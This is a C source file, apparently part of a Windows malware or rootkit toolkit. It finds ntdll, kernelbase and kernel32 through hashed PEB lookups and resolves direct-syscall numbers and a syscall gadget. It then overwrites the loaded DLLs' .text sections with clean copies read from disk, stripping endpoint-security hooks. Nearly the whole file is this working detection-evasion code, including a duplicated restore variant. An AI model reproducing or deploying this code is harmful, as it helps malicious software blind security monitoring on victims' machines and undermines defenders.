#include "Syscalls.h"
#include <Shlwapi.h>

// Fix memory macros cleanly
#ifndef NEW_ARRAY
#define NEW_ARRAY(type, size) (type*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, (size))
#endif
#ifndef FREE
#define FREE(ptr) HeapFree(GetProcessHeap(), 0, (ptr))
#endif
#ifndef i_memset
#define i_memset memset
#endif
#ifndef i_memcpy
#define i_memcpy memcpy
#endif


// Explicit definition block to resolve the missing type errors instantly
typedef struct _NT_FILE_STANDARD_INFORMATION_LOCAL {
	LARGE_INTEGER AllocationSize;
	LARGE_INTEGER EndOfFile;
	ULONG         NumberOfLinks;
	BOOLEAN       DeletePending;
	BOOLEAN       Directory;
} NT_FILE_STANDARD_INFORMATION_LOCAL;


// Fixed: Unified LPCSTR definition signatures
static DWORD GetSyscallNumber(LPCSTR functionName)
{
#ifdef _WIN64
	LPBYTE dllBase = (LPBYTE)PebGetModuleHandle(0x3cfa685d);
	if (dllBase)
	{
		PIMAGE_NT_HEADERS ntHeaders = (PIMAGE_NT_HEADERS)(dllBase + ((PIMAGE_DOS_HEADER)dllBase)->e_lfanew);
		PIMAGE_EXPORT_DIRECTORY exportDirectory = (PIMAGE_EXPORT_DIRECTORY)(dllBase + ntHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress);
		PNT_IMAGE_RUNTIME_FUNCTION_ENTRY exceptionDirectory = (PNT_IMAGE_RUNTIME_FUNCTION_ENTRY)(dllBase + ntHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXCEPTION].VirtualAddress);

		PDWORD addressTable = (PDWORD)(dllBase + exportDirectory->AddressOfFunctions);
		PDWORD nameTable = (PDWORD)(dllBase + exportDirectory->AddressOfNames);
		PWORD ordinalTable = (PWORD)(dllBase + exportDirectory->AddressOfNameOrdinals);

		DWORD syscallNumber = 0;
		for (DWORD i = 0; exceptionDirectory[i].BeginAddress; i++)
		{
			for (DWORD j = 0; j < exportDirectory->NumberOfFunctions; j++)
			{
				if (addressTable[ordinalTable[j]] == exceptionDirectory[i].BeginAddress)
				{
					if (!StrCmpA((LPCSTR)(dllBase + nameTable[j]), functionName))
					{
						return syscallNumber;
					}
					else if (*(USHORT*)(dllBase + nameTable[j]) == 'wZ')
					{
						syscallNumber++;
					}
				}
			}
		}
	}
#endif
	return -1;
}

static DWORD HashStringW(LPCWSTR str) {
	DWORD hash = 0x811c9dc5;
	while (*str) {
		WCHAR c = *str;
		if (c >= L'A' && c <= L'Z') c += 32;
		hash ^= c;
		hash *= 0x01000193;
		str++;
	}
	return hash;
}

LPVOID PebGetModuleHandle(DWORD moduleHash) {
#ifdef _WIN64
	PPEB peb = (PPEB)__readgsqword(0x60);
#else
	PPEB peb = (PPEB)__readfsdword(0x30);
#endif
	PLIST_ENTRY head = &peb->Ldr->InMemoryOrderModuleList;
	PLIST_ENTRY current = head->Flink;

	while (current != head && current != NULL) {
		PINTERNAL_LDR_DATA_TABLE_ENTRY entry = CONTAINING_RECORD(current, INTERNAL_LDR_DATA_TABLE_ENTRY, InMemoryOrderLinks);
		if (entry->BaseDllName.Buffer != NULL) {
			if (HashStringW(entry->BaseDllName.Buffer) == moduleHash) {
				return entry->DllBase;
			}
		}
		current = current->Flink;
	}
	return NULL;
}

BOOL IsAtLeastWindows10() {
#ifdef _WIN64
	PPEB peb = (PPEB)__readgsqword(0x60);
#else
	PPEB peb = (PPEB)__readfsdword(0x30);
#endif
	ULONG majorVersion = *(PULONG)((PBYTE)peb + (sizeof(void*) == 8 ? 0x118 : 0xA4));
	return (majorVersion >= 10);
}

static LPVOID GetSyscallGadget() {
#ifdef _WIN64
	LPVOID dllBase = PebGetModuleHandle(0x3cfa685d);
	if (dllBase) {
		PIMAGE_NT_HEADERS ntHeaders = (PIMAGE_NT_HEADERS)((LPBYTE)dllBase + ((PIMAGE_DOS_HEADER)dllBase)->e_lfanew);
		for (WORD i = 0; i < ntHeaders->FileHeader.NumberOfSections; i++) {
			PIMAGE_SECTION_HEADER sectionHeader = (PIMAGE_SECTION_HEADER)((ULONG_PTR)IMAGE_FIRST_SECTION(ntHeaders) + (i * (ULONG_PTR)IMAGE_SIZEOF_SECTION_HEADER));
			if (!StrCmpIA((LPCSTR)sectionHeader->Name, ".text")) {
				LPBYTE virtualAddress = (LPBYTE)((ULONG_PTR)dllBase + (ULONG_PTR)sectionHeader->VirtualAddress);
				DWORD virtualSize = sectionHeader->Misc.VirtualSize;
				for (LPBYTE ptr = virtualAddress; ptr < virtualAddress + virtualSize - 4; ptr++) {
					if ((*(LPDWORD)ptr & 0xffffff) == 0xc3050f) {
						return ptr;
					}
				}
			}
		}
	}
#endif
	return NULL;
}

static BOOL InitializeSyscalls() {
#ifdef _WIN64
	SyscallGadget = GetSyscallGadget();
	if (!SyscallGadget) return FALSE;
	NtCreateFileSyscallNumber = GetSyscallNumber("NtCreateFile");
	NtQueryInformationFileSyscallNumber = GetSyscallNumber("NtQueryInformationFile");
	NtReadFileSyscallNumber = GetSyscallNumber("NtReadFile");
	NtProtectVirtualMemorySyscallNumber = GetSyscallNumber("NtProtectVirtualMemory");
	return (NtCreateFileSyscallNumber != -1 && NtQueryInformationFileSyscallNumber != -1 && NtReadFileSyscallNumber != -1 && NtProtectVirtualMemorySyscallNumber != -1);
#else
	return FALSE;
#endif
}

static BOOL SyscallReadFileContent(LPCWSTR path, LPBYTE* data, LPDWORD size) {
	BOOL result = FALSE;
	WCHAR fullPath[MAX_PATH + 1];
	StrCpyW(fullPath, L"\\??\\");
	StrCatW(fullPath, path);

	UNICODE_STRING fullPathString;
	RtlInitUnicodeString(&fullPathString, fullPath);
	OBJECT_ATTRIBUTES objAttribs;
	i_memset(&objAttribs, 0, sizeof(OBJECT_ATTRIBUTES));
	InitializeObjectAttributes(&objAttribs, &fullPathString, OBJ_CASE_INSENSITIVE, NULL, NULL);

	IO_STATUS_BLOCK ioStatusBlock;
	i_memset(&ioStatusBlock, 0, sizeof(IO_STATUS_BLOCK));
	HANDLE file;

	if (NT_SUCCESS(SyscallNtCreateFile(&file, GENERIC_READ | SYNCHRONIZE, &objAttribs, &ioStatusBlock, NULL, FILE_ATTRIBUTE_NORMAL, FILE_SHARE_READ, FILE_OPEN, FILE_NON_DIRECTORY_FILE | FILE_SYNCHRONOUS_IO_NONALERT, NULL, 0)))
	{
		// 1. Change the struct name to our local definition
		NT_FILE_STANDARD_INFORMATION_LOCAL fileInfo;

		// 2. Change the sizeof parameter to match the new local struct
		i_memset(&fileInfo, 0, sizeof(NT_FILE_STANDARD_INFORMATION_LOCAL));
		i_memset(&ioStatusBlock, 0, sizeof(IO_STATUS_BLOCK));

		// 3. Keep the remaining logic exactly identical
		if (NT_SUCCESS(SyscallNtQueryInformationFile(file, &ioStatusBlock, &fileInfo, sizeof(fileInfo), (FILE_INFORMATION_CLASS)5)))
		{
			LPBYTE fileData = NEW_ARRAY(BYTE, (DWORD)fileInfo.EndOfFile.QuadPart);
			LARGE_INTEGER byteOffset;
			byteOffset.QuadPart = 0;
			i_memset(&ioStatusBlock, 0, sizeof(IO_STATUS_BLOCK));

			if (SyscallNtReadFile(file, NULL, NULL, NULL, &ioStatusBlock, fileData, (ULONG)fileInfo.EndOfFile.QuadPart, &byteOffset, NULL) == ERROR_SUCCESS) {
				*data = fileData;
				if (size) *size = (DWORD)fileInfo.EndOfFile.QuadPart;
				result = TRUE;
			}
			else {
				FREE(fileData);
			}
		}
		CloseHandle(file);
	}
	return result;
}

static BOOL UnhookDll(LPCWSTR moduleName, DWORD moduleHash) {
	BOOL result = FALSE;
#ifdef _WIN64
	WCHAR path[MAX_PATH + 1];
	StrCpyW(path, L"C:\\Windows\\System32\\");
	StrCatW(path, moduleName);

	LPVOID dll = PebGetModuleHandle(moduleHash);
	if (dll) {
		LPBYTE originalDll;
		DWORD fileSize = 0;
		if (SyscallReadFileContent(path, &originalDll, &fileSize) && ((PIMAGE_DOS_HEADER)originalDll)->e_magic == IMAGE_DOS_SIGNATURE) {
			PIMAGE_NT_HEADERS ntHeaders = (PIMAGE_NT_HEADERS)((ULONG_PTR)originalDll + ((PIMAGE_DOS_HEADER)originalDll)->e_lfanew);
			for (WORD i = 0; i < ntHeaders->FileHeader.NumberOfSections; i++) {
				PIMAGE_SECTION_HEADER sectionHeader = (PIMAGE_SECTION_HEADER)((ULONG_PTR)IMAGE_FIRST_SECTION(ntHeaders) + i * IMAGE_SIZEOF_SECTION_HEADER);
				if (!StrCmpIA((LPCSTR)sectionHeader->Name, ".text")) {
					LPVOID virtualAddress = (LPVOID)((ULONG_PTR)dll + (ULONG_PTR)sectionHeader->VirtualAddress);
					SIZE_T virtualSize = sectionHeader->SizeOfRawData;

					// Fixed: Strict 32bit unsigned long protection tracking properties
					ULONG oldProtect = 0;
					if (NT_SUCCESS(SyscallNtProtectVirtualMemory((HANDLE)-1, &virtualAddress, &virtualSize, PAGE_EXECUTE_READWRITE, &oldProtect))) {
						i_memcpy(virtualAddress, (LPVOID)((ULONG_PTR)originalDll + (ULONG_PTR)sectionHeader->PointerToRawData), sectionHeader->SizeOfRawData);
						SyscallNtProtectVirtualMemory((HANDLE)-1, &virtualAddress, &virtualSize, oldProtect, &oldProtect);
						result = TRUE;
					}
					break;
				}
			}
			FREE(originalDll);
		}
	}
#endif
	return result;
}
static BOOL UnhookDllback(LPCWSTR moduleName, DWORD moduleHash) {
	BOOL result = FALSE;
#ifdef _WIN64
	WCHAR path[MAX_PATH + 1];
	StrCpyW(path, L"C:\\Windows\\System32\\");
	StrCatW(path, moduleName);

	LPVOID dll = PebGetModuleHandle(moduleHash);
	if (dll) {
		LPBYTE originalDll;
		DWORD fileSize = 0;
		if (SyscallReadFileContent(path, &originalDll, &fileSize) && ((PIMAGE_DOS_HEADER)originalDll)->e_magic == IMAGE_DOS_SIGNATURE) {
			PIMAGE_NT_HEADERS ntHeaders = (PIMAGE_NT_HEADERS)((ULONG_PTR)originalDll + ((PIMAGE_DOS_HEADER)originalDll)->e_lfanew);
			for (WORD i = 0; i < ntHeaders->FileHeader.NumberOfSections; i++) {
				PIMAGE_SECTION_HEADER sectionHeader = (PIMAGE_SECTION_HEADER)((ULONG_PTR)IMAGE_FIRST_SECTION(ntHeaders) + i * IMAGE_SIZEOF_SECTION_HEADER);
				if (!StrCmpIA((LPCSTR)sectionHeader->Name, ".text")) {

					// STABILIZED VARIABLES FOR NTPROTECT
					LPVOID baseAddress = (LPVOID)((ULONG_PTR)dll + (ULONG_PTR)sectionHeader->VirtualAddress);
					SIZE_T regionSize = sectionHeader->SizeOfRawData;
					ULONG oldProtect = 0;

					// 1. Create independent tracking copies for the restoration step
					LPVOID restoreAddress = baseAddress;
					SIZE_T restoreSize = regionSize;

					// Pass our first set of variables by reference
					if (NT_SUCCESS(SyscallNtProtectVirtualMemory((HANDLE)-1, &baseAddress, &regionSize, PAGE_EXECUTE_READWRITE, &oldProtect))) {

						// Copy clean original bytes back over the hooks
						i_memcpy(baseAddress, (LPVOID)((ULONG_PTR)originalDll + (ULONG_PTR)sectionHeader->PointerToRawData), sectionHeader->SizeOfRawData);

						// 2. FIXED: Pass the clean tracking copies back to restore permissions safely!
						SyscallNtProtectVirtualMemory((HANDLE)-1, &restoreAddress, &restoreSize, oldProtect, &oldProtect);
						result = TRUE;
					}
					break;
				}
			}
			FREE(originalDll);
		}
	}
#endif
	return result;
}


VOID Unhook() {
	if (IsAtLeastWindows10()) {
		if (InitializeSyscalls()) {
			UnhookDll(L"ntdll.dll", 0x3cfa685d);
			UnhookDll(L"kernelbase.dll", 0x2defbae3);
			UnhookDll(L"kernel32.dll", 0x6a4abc5b);
		}
	}
}
